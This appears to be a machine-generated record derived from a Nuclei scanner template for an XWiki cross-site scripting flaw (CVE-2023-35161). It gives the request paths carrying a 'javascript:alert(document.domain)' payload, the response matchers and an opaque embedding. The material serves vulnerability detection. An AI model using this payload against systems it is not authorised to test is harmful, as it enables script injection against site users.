# Slot: ae44ae3b2edf0dac
## Domain
security/nuclei/medium

## Invariant
XWiki >= 6.2-milestone-1 - Cross-Site Scripting

## Context
tags: cve, cve2023, xwiki, xss, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2023/CVE-2023-35161.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/xwiki/bin/view/AppWithinMinutes/DeleteApplication?appName=Menu&resolve=true&xredirect=javascript:alert(document.domain)', '{{BaseURL}}/bin/view/AppWithinMinutes/DeleteApplication?appName=Menu&resolve=true&xredirect=javascript:alert(document.domain)']

## Gate
- word part=body values=['javascript:alert(document.domain)', 'DeleteApplication', 'data-xwiki'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[200, 401] cond=or

## Embedding
4+0I/BD+9Af3BAsAAwj+CPMRAwITAg3q7xkE6QbHBfIE/gIB+gD5ERMD+gTz7/T8BvoU8QUL/f0UEPj4///JGwkQ+e3yAv8E+yAUAwbuB/n1/fjw/goGGQoK//Is/+f+HPwEf/YJ7/kf++zlCvwJDBrcBer3BAMKAfcb+gMO/xD4EvoFAAYADQH3Bv78AQPz9x36EAPzBxbr/PUHFQX+Av/p+SsM0gIa//rt+wLuCgQBCgQOA/vxHhD8AQMFDfn07QkMB/oGB+UfDfv/6Pz/+QgC6P4H+uoC8xMOBOkG6JH0+/jn+QD5//8bFPjb8QIS6wcCAfjq9Pv7IQ4D7gIAENgLC/sOAADyAfjkBvP66xD0DBT4FQr38Q8E+Ab88/8a/wnzH/n/Hfn5+Qvy+f0MCf8B+QIP9QYHCPDxAvsQAqH9Bwv0/hzl7BQNEAH5/BAR9/8C/gcxDwD+7xIXBOD1DRD5DRACBPb4BPz4DfYN/gXv9QThBQ8NC//4+gL9Dxb3

## Metadata
- source: marked
- severity: medium
